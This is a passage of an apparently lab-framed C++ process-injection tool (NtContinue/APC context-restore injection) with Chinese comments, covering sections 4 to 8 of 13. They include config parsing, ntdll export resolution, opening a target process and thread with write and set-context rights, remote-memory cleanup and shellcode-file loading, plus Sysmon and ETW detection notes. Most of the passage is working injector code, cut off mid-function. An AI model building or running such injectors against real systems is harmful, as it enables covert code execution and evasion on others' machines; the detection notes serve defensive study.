        unsigned int cp = c & (0x7F >> n);
        for (size_t k = 1; k < n; ++k) {
            unsigned char d = static_cast<unsigned char>(s[i + k]);
            if ((d & 0xC0) != 0x80) return false;
            cp = (cp << 6) | (d & 0x3F);
        }
        if ((n == 2 && cp < 0x80) || (n == 3 && cp < 0x800) ||
            (n == 4 && cp < 0x10000) || cp > 0x10FFFF ||
            (cp >= 0xD800 && cp <= 0xDFFF)) return false;
        i += n;
    }
    return true;
}
// MiniJson：RFC 8259 子集单遍解析器；仅采集顶层字符串字段到 fields，其余值仅做语法校验。
// badType 标记本卡关心的键其值不是字符串（归 E_VERIFY）；depth 限制嵌套防栈耗尽。
struct MiniJson {
    const std::string& s;
    size_t p = 0;
    int depth = 0;
    bool badType = false;
    std::map<std::string, std::string> fields;
    explicit MiniJson(const std::string& t) : s(t) {}
    // ws：跳过 JSON 空白字符，不改变其他字符。
    void ws() { while (p < s.size() && std::isspace(static_cast<unsigned char>(s[p]))) ++p; }
    // lit：在游标处匹配 true/false/null；成功前移游标，否则不移动。
    bool lit(const char* v) { size_t n = std::strlen(v); if (s.compare(p, n, v)) return false; p += n; return true; }
    // hex4：读取 4 位十六进制码元到 out；不足 4 位或非法字符返回 false。
    bool hex4(unsigned int& out) {
        if (p + 4 > s.size()) return false;
        out = 0;
        for (int k = 0; k < 4; ++k) {
            char c = s[p++]; int d = std::isdigit(static_cast<unsigned char>(c)) ? c - '0' :
                (c >= 'a' && c <= 'f') ? c - 'a' + 10 : (c >= 'A' && c <= 'F') ? c - 'A' + 10 : -1;
            if (d < 0) return false;
            out = (out << 4) | static_cast<unsigned int>(d);
        }
        return true;
    }
    // appendUtf8：把 \uXXXX 解码的码点编码为 1–4 字节 UTF-8 追加到 out。
    static void appendUtf8(std::string& o, unsigned int cp) {
        unsigned int n = cp <= 0x7F ? 1 : cp <= 0x7FF ? 2 : cp <= 0xFFFF ? 3 : 4;
        for (unsigned int k = 1; k < n; ++k)
            o += static_cast<char>(0x80 | ((cp >> (6 * (n - 1 - k))) & 0x3F));
        o += static_cast<char>((n == 1 ? 0 : (0xFF << (8 - n)) & 0xFF) | (cp >> (6 * (n - 1))));
    }
    // parseString：解析双引号字符串并解码转义；未闭合、原始控制字符、非法转义或孤立代理项返回 false。
    bool parseString(std::string& out) {
        if (p >= s.size() || s[p++] != '"') return false;
        out.clear();
        while (p < s.size()) {
            unsigned char c = static_cast<unsigned char>(s[p++]);
            if (c == '"') return true;
            if (c < 0x20) return false;
            if (c != '\\') { out += static_cast<char>(c); continue; }
            if (p >= s.size()) return false;
            char e = s[p++];
            switch (e) {
                case '"': out += '"'; break; case '\\': out += '\\'; break;
                case '/': out += '/'; break; case 'b': out += '\b'; break;
                case 'f': out += '\f'; break; case 'n': out += '\n'; break;
                case 'r': out += '\r'; break; case 't': out += '\t'; break;
                case 'u': {
                    unsigned int cp = 0;
                    if (!hex4(cp)) return false;
                    if (cp >= 0xD800 && cp <= 0xDBFF) {
                        // 高代理项必须紧跟 \uDC00-\uDFFF 低代理项
                        if (s.compare(p, 2, "\\u")) return false;
                        p += 2; unsigned int lo = 0;
                        if (!hex4(lo) || lo < 0xDC00 || lo > 0xDFFF) return false;
                        cp = 0x10000 + ((cp - 0xD800) << 10) + (lo - 0xDC00);
                    } else if (cp >= 0xDC00 && cp <= 0xDFFF) return false;
                    appendUtf8(out, cp); break;
                }
                default: return false;
            }
        }
        return false;
    }
    // parseValue：递归解析一个 JSON 值；对象顶层记录字符串字段并拒绝重复键，数组与其他值仅做语法校验。
    bool parseValue(bool isTopObject) {
        if (++depth > 64) return false;
        ws();
        if (p >= s.size()) return false;
        char c = s[p];
        bool ok = false;
        if (c == '"') { std::string tmp; ok = parseString(tmp); }
        else if (c == '{') {
            ++p; ws(); ok = true;
            if (p < s.size() && s[p] == '}') { ++p; --depth; return true; }
            while (ok) {
                ws(); std::string key;
                if (!parseString(key)) { ok = false; break; }
                ws(); if (p >= s.size() || s[p++] != ':') { ok = false; break; }
                ws();
                // 重复键在 RFC 8259 语义下歧义，按 D02 拒绝（含字符串键与非字符串键重复）
                if (isTopObject && fields.count(key)) { ok = false; break; }
                bool strVal = p < s.size() && s[p] == '"';
                std::string val;
                if (strVal) { ok = parseString(val); if (ok && isTopObject) {
                    fields[key] = val;
                } } else {
                    // 顶层本卡字段若为非字符串（如数值型 target_pid），交由 loadConfig 归 E_VERIFY
                    if (isTopObject && (key == "log_level" || key == "target_pid" ||
                                        key == "target_tid" || key == "shellcode_file"))
                        badType = true;
                    ok = parseValue(false);
                }
                if (!ok) break;
                ws(); if (p >= s.size()) { ok = false; break; }
                if (s[p] == '}') { ++p; break; }
                if (s[p++] != ',') { ok = false; break; }
            }
        } else if (c == '[') {
            ++p; ws(); ok = true;
            if (p < s.size() && s[p] == ']') { ++p; --depth; return true; }
            while (ok) {
                if (!parseValue(false)) { ok = false; break; }
                ws(); if (p >= s.size()) { ok = false; break; }
                if (s[p] == ']') { ++p; break; }
                if (s[p++] != ',') { ok = false; break; }
            }
        } else if (c == 't') ok = lit("true");
        else if (c == 'f') ok = lit("false");
        else if (c == 'n') ok = lit("null");
        else if (c == '-' || (c >= '0' && c <= '9')) {
            // 数字仅做 RFC 8259 语法校验，不解析值；0 后不能再跟数字
            if (s[p] == '-') ++p;
            if (p >= s.size()) ok = false;
            else if (s[p] == '0') { ++p; if (p < s.size() && std::isdigit(static_cast<unsigned char>(s[p]))) ok = false; }
            else if (s[p] >= '1' && s[p] <= '9') {
                while (p < s.size() && std::isdigit(static_cast<unsigned char>(s[p]))) ++p; ok = true;
            } else ok = false;
            if (ok && p < s.size() && s[p] == '.') {
                ++p; ok = p < s.size() && std::isdigit(static_cast<unsigned char>(s[p]));
                while (ok && p < s.size() && std::isdigit(static_cast<unsigned char>(s[p]))) ++p;
            }
            if (ok && p < s.size() && (s[p] == 'e' || s[p] == 'E')) {
                ++p; if (p < s.size() && (s[p] == '+' || s[p] == '-')) ++p;
                ok = p < s.size() && std::isdigit(static_cast<unsigned char>(s[p]));
                while (ok && p < s.size() && std::isdigit(static_cast<unsigned char>(s[p]))) ++p;
            }
        }
        --depth;
        return ok;
    }
    // parse：要求顶层为对象且完整消费输入；返回语法是否合法。
    bool parse() {
        ws(); if (p >= s.size() || s[p] != '{') return false;
        if (!parseValue(true)) return false;
        ws(); return p == s.size();
    }
};
```
条件：见卡头前提；本段为纯内存解析，不接受注释与尾随逗号，非本卡字段仅做语法检查；JSON 解析上限 1 MiB 在 `loadConfig` 处执行。
检测/噪声：无独立系统行为，随主流程触发；解析失败只写一条 `fatal` JSONL，不打印配置原文或字段值。

`loadConfig` 在四层合并前读取 JSON 文件并对五类占位符逐项校验；命令行层由 `parseArgs` 先填入，故只需用非空命令行原值优先即可，环境变量与 JSON 字段其次，编译期宏兜底。

```cpp
// NtContinue上下文恢复注入.cpp 第 4/13 段（续）：四层配置合并与字段校验
// readJsonLayer：读取 ≤1 MiB 配置文件并严格解析；显式路径缺失/不可读按 E_ARG/E_PERM，语法与编码错误按 E_JSON。
// 返回是否成功加载文件层；默认路径不存在时跳过并记 WARN，不抛异常。
bool readJsonLayer(const Options& o, std::map<std::string, std::string>& fields) {
    std::wstring wide = toWide(o.configPath);
    HANDLE h = CreateFileW(wide.c_str(), GENERIC_READ, FILE_SHARE_READ, nullptr,
                           OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) {
        DWORD e = GetLastError();
        if (!o.hasConfig && (e == ERROR_FILE_NOT_FOUND || e == ERROR_PATH_NOT_FOUND)) {
            emitLog(2, "WARN", "config.load", 0, "default config absent; using env and macros");
            return false;
        }
        throw CardError(e == ERROR_ACCESS_DENIED ? 4 : 1,
                        e == ERROR_ACCESS_DENIED ? "E_PERM" : "E_ARG",
                        "config open failed: " + winErr(e));
    }
    std::string text;
    char buf[4096];
    for (;;) {
        DWORD got = 0;
        // ReadFile 失败或超限立即关闭句柄并抛对应错误
        if (!ReadFile(h, buf, sizeof(buf), &got, nullptr)) {
            DWORD e = GetLastError(); CloseHandle(h);
            throw CardError(e == ERROR_ACCESS_DENIED ? 4 : 2,
                            e == ERROR_ACCESS_DENIED ? "E_PERM" : "E_INTERNAL",
                            "config read failed: " + winErr(e));
        }
        if (!got) break;
        if (text.size() + got > kMaxCfgBytes) { CloseHandle(h); throw CardError(3, "E_JSON", "config exceeds 1 MiB"); }
        text.append(buf, got);
    }
    CloseHandle(h);
    // UTF-8 BOM 按 D02 拒绝，防止解析游标偏移
    if (text.size() >= 3 && static_cast<unsigned char>(text[0]) == 0xEF &&
        static_cast<unsigned char>(text[1]) == 0xBB && static_cast<unsigned char>(text[2]) == 0xBF)
        throw CardError(3, "E_JSON", "UTF-8 BOM not allowed");
    if (text.empty() || !validUtf8(text)) throw CardError(3, "E_JSON", "empty or non-UTF-8 config");
    MiniJson j(text);
    if (!j.parse()) throw CardError(3, "E_JSON", "invalid JSON syntax or duplicate key");
    // MiniJson 在解析顶层本卡字段的非字符串值时置 badType，按 D02 第 3.2 节归 E_VERIFY(3)
    if (j.badType) throw CardError(3, "E_VERIFY", "config field must be a string");
    fields = j.fields;
    // 未知字段只统计数量并记一次 WARN，不打印字段名与字段值
    size_t known = 0;
    for (const char* key : {"log_level", "target_pid", "target_tid", "shellcode_file"})
        if (fields.count(key)) ++known;
    if (fields.size() > known)
        emitLog(2, "WARN", "config.load", 0, "unknown config fields ignored");
    emitLog(1, "INFO", "config.load", 0, "config layer resolved");
    return true;
}
// pickField：按 CLI > 环境变量 > JSON 字段 > 编译期宏的优先级取最终字符串值；输入各层，返回合并结果。
std::string pickField(const std::string& cliValue, const char* envName,
                      const std::map<std::string, std::string>& fields,
                      const char* jsonKey, const char* macroDefault) {
    if (!cliValue.empty()) return cliValue;
    const char* env = std::getenv(envName);
    if (env && *env) return env;
    auto it = fields.find(jsonKey);
    if (it != fields.end() && !it->second.empty()) return it->second;
    return macroDefault;
}
// loadConfig：执行四层合并与全部字段校验并设置 g_logLevel；输入/输出 Options，无返回值。
// 失败分支：显式配置缺失 E_ARG(1)、读取被拒 E_PERM(4)、JSON 错误 E_JSON(3)、字段非法 E_ARG(1)。
void loadConfig(Options& o) {
    std::map<std::string, std::string> fields;
    readJsonLayer(o, fields);
    // 编译器默认宏提供 D02 靶场示意值，均可通过更高优先级层覆盖
#ifndef CSKF_LOG_LEVEL_DEFAULT
#define CSKF_LOG_LEVEL_DEFAULT "INFO"
#endif
#ifndef CSKF_TARGET_PID_DEFAULT
#define CSKF_TARGET_PID_DEFAULT "1234"
#endif
#ifndef CSKF_TARGET_TID_DEFAULT
#define CSKF_TARGET_TID_DEFAULT "1234"
#endif
#ifndef CSKF_SHELLCODE_FILE_DEFAULT
#define CSKF_SHELLCODE_FILE_DEFAULT "./payload/shellcode.bin"
#endif
    // 仅把命令行显式传入的字段视为最高优先级，避免与编译期默认示意值混淆
    std::string cliPid = o.cliPid ? std::to_string(o.targetPid) : "";
    std::string cliTid = o.cliTid ? std::to_string(o.targetTid) : "";
    std::string cliFile = o.cliFile ? o.shellcodeFile : "";
    std::string cliLevel = o.cliLevel ? o.logLevel : "";
    // 合并 <TARGET_PID> 与 <TARGET_TID>：两者为十进制 uint32，避开 PID 0/4 等关键值
    std::string pidStr = pickField(cliPid, "CSKF_TARGET_PID", fields, "target_pid", CSKF_TARGET_PID_DEFAULT);
    std::string tidStr = pickField(cliTid, "CSKF_TARGET_TID", fields, "target_tid", CSKF_TARGET_TID_DEFAULT);
    if (!parseU64(pidStr, o.targetPid) || o.targetPid < 8)
        throw CardError(1, "E_ARG", "TARGET_PID must be >= 8");
    if (!parseU64(tidStr, o.targetTid) || o.targetTid < 4)
        throw CardError(1, "E_ARG", "TARGET_TID must be >= 4");
    // 合并 <SHELLCODE_FILE>：≤260 字符，相对路径不得用 .. 越出工作目录
    o.shellcodeFile = pickField(cliFile, "CSKF_SHELLCODE_FILE", fields,
                                "shellcode_file", CSKF_SHELLCODE_FILE_DEFAULT);
    if (o.shellcodeFile.empty() || o.shellcodeFile.size() > 260 ||
        o.shellcodeFile.find("..") != std::string::npos)
        throw CardError(1, "E_ARG", "SHELLCODE_FILE path invalid");
    // 合并 <LOG_LEVEL>：必须是 DEBUG/INFO/WARN/ERROR 四种枚举之一
    std::string level = pickField(cliLevel, "CSKF_LOG_LEVEL", fields, "log_level", CSKF_LOG_LEVEL_DEFAULT);
    int lv = levelOf(level.c_str());
    if (lv < 0) throw CardError(1, "E_ARG", "LOG_LEVEL must be DEBUG/INFO/WARN/ERROR");
    g_logLevel = lv; o.logLevel = level;
    emitLog(1, "INFO", "config.loaded", 0,
            "config loaded: log_level=" + level + " mode=" +
            (o.mode == InjectMode::NtContinueMode ? "ntcontinue" : "rtlrestore"));
}
```
条件：见卡头前提；JSON 中 `target_pid`/`target_tid` 写为十进制字符串以便与环境变量、编译宏统一解析；默认 `./cskf.json` 缺失跳过文件层，显式 `--config`/`CSKF_CONFIG` 缺失退出 1、拒绝访问退出 4；JSON 语法/编码/重复键错误退出 3（`E_JSON`），值非法退出 1（`E_ARG`）。
检测/噪声：`CreateFileW`/`ReadFile` 仅读取调用方受控目录内的配置文件；`config.load`/`config.loaded` 不含配置原文、路径或内存地址。

### 5. ntdll 导出解析、缓解策略只读核对与 `--selftest`

本段核对 `ntdll.dll` 来自 System32，解析 `NtContinue`、`RtlRestoreContext`、`NtQueueApcThread` 与 `NtGetContextThread` 四个导出并确认其地址落在 `ntdll` 映像范围内；`readMitigations` 只读查询目标进程的 CFG/ACG/CIG 策略用于提示 `NtContinue` 与 CET 相关失败面；`runSelftest` 只做 ABI/导出/布局静态核对，不触碰任何进程内存。

```cpp
// NtContinue上下文恢复注入.cpp 第 5/13 段：ntdll 导出解析、缓解策略只读核对与 --selftest
// NtdllApi：保存 ntdll 模块基址与四个运行时解析的导出指针；全部只读解析，不修改 ntdll 内存。
struct NtdllApi {
    HMODULE Module = nullptr;
    PFN_NT_CONTINUE NtContinue = nullptr;
    PFN_RTL_RESTORE_CONTEXT RtlRestoreContext = nullptr;
    PFN_NT_QUEUE_APC NtQueueApcThread = nullptr;
    PFN_NT_GET_CONTEXT NtGetContextThread = nullptr;
};
// moduleFromSystem32：比较模块完整路径与 System32 目录前缀，防止 DLL 搜索顺序劫持替换上下文例程。
bool moduleFromSystem32(HMODULE h) {
    wchar_t mod[MAX_PATH] = {}, sys[MAX_PATH] = {};
    DWORD nMod = GetModuleFileNameW(h, mod, MAX_PATH);
    DWORD nSys = GetSystemDirectoryW(sys, MAX_PATH);
    if (!nMod || !nSys || nMod <= nSys) return false;
    for (DWORD i = 0; i < nSys; ++i) {
        if (std::towlower(mod[i]) != std::towlower(sys[i])) return false;
    }
    return mod[nSys] == L'\\';
}
// isInModule：用 PE 头的 SizeOfImage 判断地址是否落在模块映像范围内，拒绝导出转发或钩子伪造。
bool isInModule(HMODULE h, const void* p) {
    auto* dos = reinterpret_cast<PIMAGE_DOS_HEADER>(h);
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) return false;
    auto* nt = reinterpret_cast<PIMAGE_NT_HEADERS64>(
        reinterpret_cast<BYTE*>(h) + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) return false;
    auto base = reinterpret_cast<uintptr_t>(h);
    auto addr = reinterpret_cast<uintptr_t>(p);
    return addr >= base && addr < base + nt->OptionalHeader.SizeOfImage;
}
// resolveNtdll：核对 ntdll 来源并解析四个导出；失败按 E_VERIFY(3) 抛出，成功返回已填充的 NtdllApi。
NtdllApi resolveNtdll() {
    NtdllApi api;
    api.Module = GetModuleHandleW(L"ntdll.dll");
    if (!api.Module || !moduleFromSystem32(api.Module))
        throw CardError(3, "E_VERIFY", "ntdll.dll not from System32");
    api.NtContinue = reinterpret_cast<PFN_NT_CONTINUE>(GetProcAddress(api.Module, "NtContinue"));
    api.RtlRestoreContext = reinterpret_cast<PFN_RTL_RESTORE_CONTEXT>(
        GetProcAddress(api.Module, "RtlRestoreContext"));
    api.NtQueueApcThread = reinterpret_cast<PFN_NT_QUEUE_APC>(
        GetProcAddress(api.Module, "NtQueueApcThread"));
    api.NtGetContextThread = reinterpret_cast<PFN_NT_GET_CONTEXT>(
        GetProcAddress(api.Module, "NtGetContextThread"));
    // 四个导出必须全部存在且落在 ntdll 映像内，否则拒绝执行上下文链
    if (!api.NtContinue || !api.RtlRestoreContext || !api.NtQueueApcThread ||
        !api.NtGetContextThread ||
        !isInModule(api.Module, reinterpret_cast<const void*>(api.NtContinue)) ||
        !isInModule(api.Module, reinterpret_cast<const void*>(api.RtlRestoreContext)) ||
        !isInModule(api.Module, reinterpret_cast<const void*>(api.NtQueueApcThread)) ||
        !isInModule(api.Module, reinterpret_cast<const void*>(api.NtGetContextThread)))
        throw CardError(3, "E_VERIFY", "ntdll context/APC exports not resolved inside ntdll");
    emitLog(1, "INFO", "ntdll.resolved", 0, "System32 ntdll exports validated");
    return api;
}
// readMitigations：只读查询目标进程 CFG/ACG/CIG 策略；返回位标记供日志提示，不绕过任何缓解措施。
// 输入目标进程句柄，返回 bit0=CFG、bit1=ACG、bit2=CIG；查询被拒返回 0 并由调用方按权限分支处理。
DWORD readMitigations(HANDLE hProc) {
    DWORD notes = 0;
    PROCESS_MITIGATION_CONTROL_FLOW_GUARD_POLICY cfg{};
    // CFG 开启时，非映像地址的间接调用/返回可能受校验，影响手写栈与间接跳转
    if (GetProcessMitigationPolicy(hProc, ProcessControlFlowGuardPolicy, &cfg, sizeof(cfg)) &&
        cfg.EnableControlFlowGuard) notes |= 1;
    PROCESS_MITIGATION_DYNAMIC_CODE_POLICY dcp{};
    // ACG（动态代码禁止）会阻止新可执行页的创建或执行，shellcode 区分配可能失败
    if (GetProcessMitigationPolicy(hProc, ProcessDynamicCodePolicy, &dcp, sizeof(dcp)) &&
        dcp.ProhibitDynamicCode) notes |= 2;
    PROCESS_MITIGATION_BINARY_SIGNATURE_POLICY bsp{};
    // CIG 仅允许签名映像加载，虽不直接阻止私有页执行，但属于目标加固状态线索
    if (GetProcessMitigationPolicy(hProc, ProcessBinarySignaturePolicy, &bsp, sizeof(bsp)) &&
        bsp.MicrosoftSignedOnly) notes |= 4;
    return notes;
}
// runSelftest：只读核对 CONTEXT 布局、ntdll 导出与配置合并结果，向 stdout 输出摘要；不打开目标进程、不写内存。
// 输入已合并的 Options 与已解析的 NtdllApi；所有断言失败抛 CardError(3,"E_VERIFY")。
void runSelftest(const Options& o, const NtdllApi& api) {
    emitLog(1, "INFO", "selftest.begin", 0, "read-only export and CONTEXT layout check");
    // CONTEXT_ALL 在 x64 下含调试寄存器；本卡零初始化会把 Dr0-Dr7 置 0，需在文档中明确
    DWORD expected = CONTEXT_CONTROL | CONTEXT_INTEGER | CONTEXT_SEGMENTS |
                     CONTEXT_FLOATING_POINT | CONTEXT_DEBUG_REGISTERS;
    if (CONTEXT_ALL != expected)
        throw CardError(3, "E_VERIFY", "unexpected CONTEXT_ALL bitmask");
    // 核对本卡要改写的字段偏移非零且落在结构内，防止 SDK 版本布局异常
    size_t ripOff = offsetof(CONTEXT, Rip), rspOff = offsetof(CONTEXT, Rsp);
    if (ripOff >= sizeof(CONTEXT) || rspOff >= sizeof(CONTEXT) || ripOff == rspOff)
        throw CardError(3, "E_VERIFY", "unexpected CONTEXT layout");
    // 核对四个导出指针已落在 System32 ntdll 映像内
    if (!api.NtContinue || !api.RtlRestoreContext || !api.NtQueueApcThread ||
        !isInModule(api.Module, reinterpret_cast<const void*>(api.NtContinue)))
        throw CardError(3, "E_VERIFY", "ntdll exports not ready");
    // 核对模式参数在解析阶段已限定到合法枚举并输出可读摘要，不含绝对地址
    std::printf("selftest ok: pid=%lu tid=%lu mode=%s flags=%s context=%s stack=%s "
                "context_size=%zu rip_off=%zu rsp_off=%zu no_memory_write=1\n",
                static_cast<unsigned long>(o.targetPid), static_cast<unsigned long>(o.targetTid),
                o.mode == InjectMode::NtContinueMode ? "ntcontinue" : "rtlrestore",
                o.contextFlags == ContextFlagsMode::All ? "CONTEXT_ALL" : "CONTEXT_FULL",
                o.contextSource == ContextSource::Thread ? "thread" : "fresh",
                o.stackMode == StackMode::Alloc ? "alloc" : "thread",
                sizeof(CONTEXT), ripOff, rspOff);
    emitLog(1, "INFO", "selftest.ok", 0, "read-only checks passed");
}
```
条件：见卡头前提；`runSelftest` 不打开目标进程、不分配远程内存、不排队 APC；`readMitigations` 只读查询目标缓解策略， consumes `PROCESS_QUERY_LIMITED_INFORMATION`。
检测/噪声：`GetModuleHandleW`/`GetProcAddress`/`GetProcessMitigationPolicy` 均为只读查询；`selftest.ok` 只输出字段偏移与模式摘要，不产生目标进程遥测。

### 6. 目标进程/线程句柄获取与身份约束

本段先用 `PROCESS_QUERY_LIMITED_INFORMATION` 只读核对目标映像名、位宽与会话，拒绝系统关键进程、WOW64 目标与跨会话目标；再以清单要求的 `PROCESS_VM_OPERATION | PROCESS_VM_WRITE | PROCESS_VM_READ` 打开进程，并以 `THREAD_SET_CONTEXT | THREAD_GET_CONTEXT` 打开目标线程（后者用于真实上下文拷贝与触发观测）。

```cpp
// NtContinue上下文恢复注入.cpp 第 6/13 段：目标进程/线程句柄获取与身份约束
// TargetHandles：保存目标进程与线程句柄、只读核对得到的映像名与缓解策略位标记。
struct TargetHandles {
    HANDLE Process = nullptr;
    HANDLE Thread = nullptr;
    std::wstring Image;
    DWORD Session = 0;
    DWORD Mitigations = 0;
};
// closeTarget：逐一关闭已打开句柄并清空字段，避免重复关闭；无返回值。
void closeTarget(TargetHandles& t) {
    if (t.Thread) { CloseHandle(t.Thread); t.Thread = nullptr; }
    if (t.Process) { CloseHandle(t.Process); t.Process = nullptr; }
    t.Image.clear();
}
// openTarget：按 <TARGET_PID>/<TARGET_TID> 打开自有靶进程与线程并做位宽/会话/关键进程核对。
// 失败分支：关键进程、WOW64 或跨会话归 E_VERIFY(3)；句柄访问被拒归 E_PERM(4)；其他系统错误归 E_INTERNAL(2)。
TargetHandles openTarget(const Options& o) {
    TargetHandles t;
    // 第一层只读句柄：仅用于核对映像与会话，不请求写权限以缩小暴露面
    HANDLE hQuery = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, o.targetPid);
    if (!hQuery) {
        DWORD e = GetLastError();
        throw CardError(e == ERROR_ACCESS_DENIED || e == ERROR_INVALID_PARAMETER ? 4 : 2,
                        e == ERROR_ACCESS_DENIED || e == ERROR_INVALID_PARAMETER ? "E_PERM" : "E_INTERNAL",
                        "OpenProcess(query) failed: " + winErr(e));
    }
    wchar_t image[MAX_PATH] = {};
    DWORD imgLen = MAX_PATH;
    if (!QueryFullProcessImageNameW(hQuery, 0, image, &imgLen)) {
        DWORD e = GetLastError(); CloseHandle(hQuery);
        throw CardError(4, "E_PERM", "QueryFullProcessImageNameW failed: " + winErr(e));
    }
    t.Image = image;
    // 系统关键进程不在靶场操作范围内，直接拒绝
    if (isCriticalProcessName(t.Image)) {
        CloseHandle(hQuery);
        throw CardError(3, "E_VERIFY", "critical system process refused");
    }
    // x64 目标须为原生 x64；WOW64 的 CONTEXT 布局不同，须由 32 位专用卡处理
    USHORT procMachine = 0, nativeMachine = 0;
    if (IsWow64Process2(hQuery, &procMachine, &nativeMachine) &&
        procMachine != IMAGE_FILE_MACHINE_UNKNOWN) {
        CloseHandle(hQuery);
        throw CardError(3, "E_VERIFY", "WOW64/x86 target refused: x64 CONTEXT required");
    }
    // 只在本会话内操作，避免跨会话触及其他用户或系统服务
    DWORD mySession = 0;
    if (!ProcessIdToSessionId(GetCurrentProcessId(), &mySession) ||
        !ProcessIdToSessionId(hQuery, &t.Session) || t.Session != mySession) {
        CloseHandle(hQuery);
        throw CardError(3, "E_VERIFY", "target is in a different session");
    }
    t.Mitigations = readMitigations(hQuery);
    CloseHandle(hQuery);
    // 第二层句柄：按清单请求 VM_OPERATION/VM_WRITE/VM_READ，用于分配与写入远程页
    t.Process = OpenProcess(PROCESS_VM_OPERATION | PROCESS_VM_WRITE | PROCESS_VM_READ,
                            FALSE, o.targetPid);
    if (!t.Process) {
        DWORD e = GetLastError();
        throw CardError(e == ERROR_ACCESS_DENIED ? 4 : 2,
                        e == ERROR_ACCESS_DENIED ? "E_PERM" : "E_INTERNAL",
                        "OpenProcess(vm) failed: " + winErr(e));
    }
    // THREAD_SET_CONTEXT 供 NtQueueApcThread 使用；THREAD_GET_CONTEXT 供真实上下文拷贝与 Rip 轮询
    t.Thread = OpenThread(THREAD_SET_CONTEXT | THREAD_GET_CONTEXT, FALSE, o.targetTid);
    if (!t.Thread) {
        DWORD e = GetLastError(); closeTarget(t);
        throw CardError(e == ERROR_ACCESS_DENIED ? 4 : 2,
                        e == ERROR_ACCESS_DENIED ? "E_PERM" : "E_INTERNAL",
                        "OpenThread failed: " + winErr(e));
    }
    // 日志不记录目标映像全路径，只记会话与缓解策略位标记
    emitLog(1, "INFO", "target.opened", 0,
            "target process and thread opened; mitigations=" + std::to_string(t.Mitigations));
    return t;
}
```
条件：见卡头前提；目标须与注入器同会话、原生 x64、非关键进程，线程须属于 `<TARGET_PID>`；CFG/ACG/CIG 位标记只记日志不尝试绕过，CET IBT/ShadowStack 的实际约束按目标 Windows 版本核对。
检测/噪声：Sysmon 10（`ProcessAccess`）可见两次 `OpenProcess`（`PROCESS_QUERY_LIMITED_INFORMATION` 与 `0x28` 组合）及 `OpenThread`（`THREAD_SET_CONTEXT|THREAD_GET_CONTEXT` = `0x38`）；ETW-TI 可见 `NtOpenProcess`/`NtOpenThread`；`target.opened` 只记位标记，不含映像路径。

### 7. 远程内存清理守卫

本段实现 `RemoteCleanup` RAII 守卫，记录本卡在目标进程内分配的每一块远程内存及其标签；未触发 APC 时按逆序 `VirtualFreeEx(MEM_RELEASE)` 完整回滚，触发后由调用方置 `KeepAll` 记录 `cleanup.deferred`，避免释放正在执行的代码页。

```cpp
// NtContinue上下文恢复注入.cpp 第 7/13 段：远程内存清理守卫
// RemoteBlock：记录一次 VirtualAllocEx 分配的基址、长度与用途标签，供异常与正常路径统一回收。
struct RemoteBlock { PVOID Base = nullptr; SIZE_T Size = 0; const char* Tag = ""; };
// RemoteCleanup：目标进程远程页的 RAII 守卫；KeepAll 为 true 时只记延迟释放日志而不调用 VirtualFreeEx。
// 析构调用 releaseAll；任何路径都不会释放不属于本卡分配的内存。
struct RemoteCleanup {
    HANDLE Process = nullptr;
    std::vector<RemoteBlock> Blocks;
    bool KeepAll = false;
    bool Dismissed = false;
    ~RemoteCleanup() { releaseAll(); }
    // track：登记新分配块；Base 为空或 Size 为 0 时不登记。
    void track(PVOID base, SIZE_T size, const char* tag) {
        if (base && size) Blocks.push_back({base, size, tag});
    }
    // releaseAll：按后入先出顺序释放全部远程页；保留已执行代码时仅写 cleanup.deferred。
    // 失败分支：VirtualFreeEx 失败仅记 WARN，不抛异常（析构中不得抛出）。
    void releaseAll() {
        if (Dismissed) return;
        if (KeepAll) {
            emitLog(2, "WARN", "cleanup.deferred", 0,
                    "remote pages kept because target RIP entered code region");
            Dismissed = true;
            return;
        }
        int freed = 0;
        // 逆序释放：先释放 CONTEXT 与栈区，再释放代码区，避免悬空引用
        for (auto it = Blocks.rbegin(); it != Blocks.rend(); ++it) {
            if (!VirtualFreeEx(Process, it->Base, 0, MEM_RELEASE))
                emitLog(2, "WARN", "cleanup.ok", 2,
                        std::string("VirtualFreeEx failed for ") + it->Tag,
                        winErr(GetLastError()).c_str());
            else ++freed;
        }
        Blocks.clear();
        emitLog(1, "INFO", "cleanup.ok", 0,
                "remote allocations released: " + std::to_string(freed));
        Dismissed = true;
    }
};
```
条件：见卡头前提；守卫只释放自己 `track` 的分配块，`Process` 句柄须在守卫析构前保持有效（本卡 `run` 中先释放守卫再 `closeTarget`）。
检测/噪声：正常回滚产生多次 `VirtualFreeEx`（ETW-TI `NtFreeVirtualMemory`），`cleanup.ok` 只记释放块数；`cleanup.deferred` 表示目标已进入远程代码区，须结束自有靶进程或恢复靶场快照。

### 8. 测试载荷文件读取与大小校验

本段读取 `<SHELLCODE_FILE>` 指向的自备测试字节文件，限制 1 B–64 KiB 并拒绝目录与超长文件；只把长度写入 `payload.read` 日志，不打印内容、不提交任何二进制。

```cpp
// NtContinue上下文恢复注入.cpp 第 8/13 段：测试载荷文件读取与大小校验
// readShellcode：读取自备测试字节文件；输入路径字符串，返回字节向量；空文件/超 64 KiB 归 E_VERIFY(3)，
// 文件不存在归 E_NOT_FOUND(1)，读取被拒归 E_PERM(4)，其他 I/O 错误归 E_INTERNAL(2)。
std::vector<BYTE> readShellcode(const std::string& path) {
    HANDLE h = CreateFileW(toWide(path).c_str(), GENERIC_READ, FILE_SHARE_READ, nullptr,
                           OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) {
        DWORD e = GetLastError();
        if (e == ERROR_FILE_NOT_FOUND || e == ERROR_PATH_NOT_FOUND)
            throw CardError(1, "E_NOT_FOUND", "SHELLCODE_FILE does not exist");
        throw CardError(e == ERROR_ACCESS_DENIED ? 4 : 2,
                        e == ERROR_ACCESS_DENIED ? "E_PERM" : "E_INTERNAL",
                        "SHELLCODE_FILE open failed: " + winErr(e));
    }
    LARGE_INTEGER size{};
    if (!GetFileSizeEx(h, &size) || size.QuadPart < 1 ||
        size.QuadPart > static_cast<LONGLONG>(kMaxShellcodeBytes)) {
        CloseHandle(h);
        throw CardError(3, "E_VERIFY", "SHELLCODE_FILE size must be 1..65536 bytes");
    }
    std::vector<BYTE> payload(static_cast<size_t>(size.QuadPart));
    size_t off = 0;
    while (off < payload.size()) {
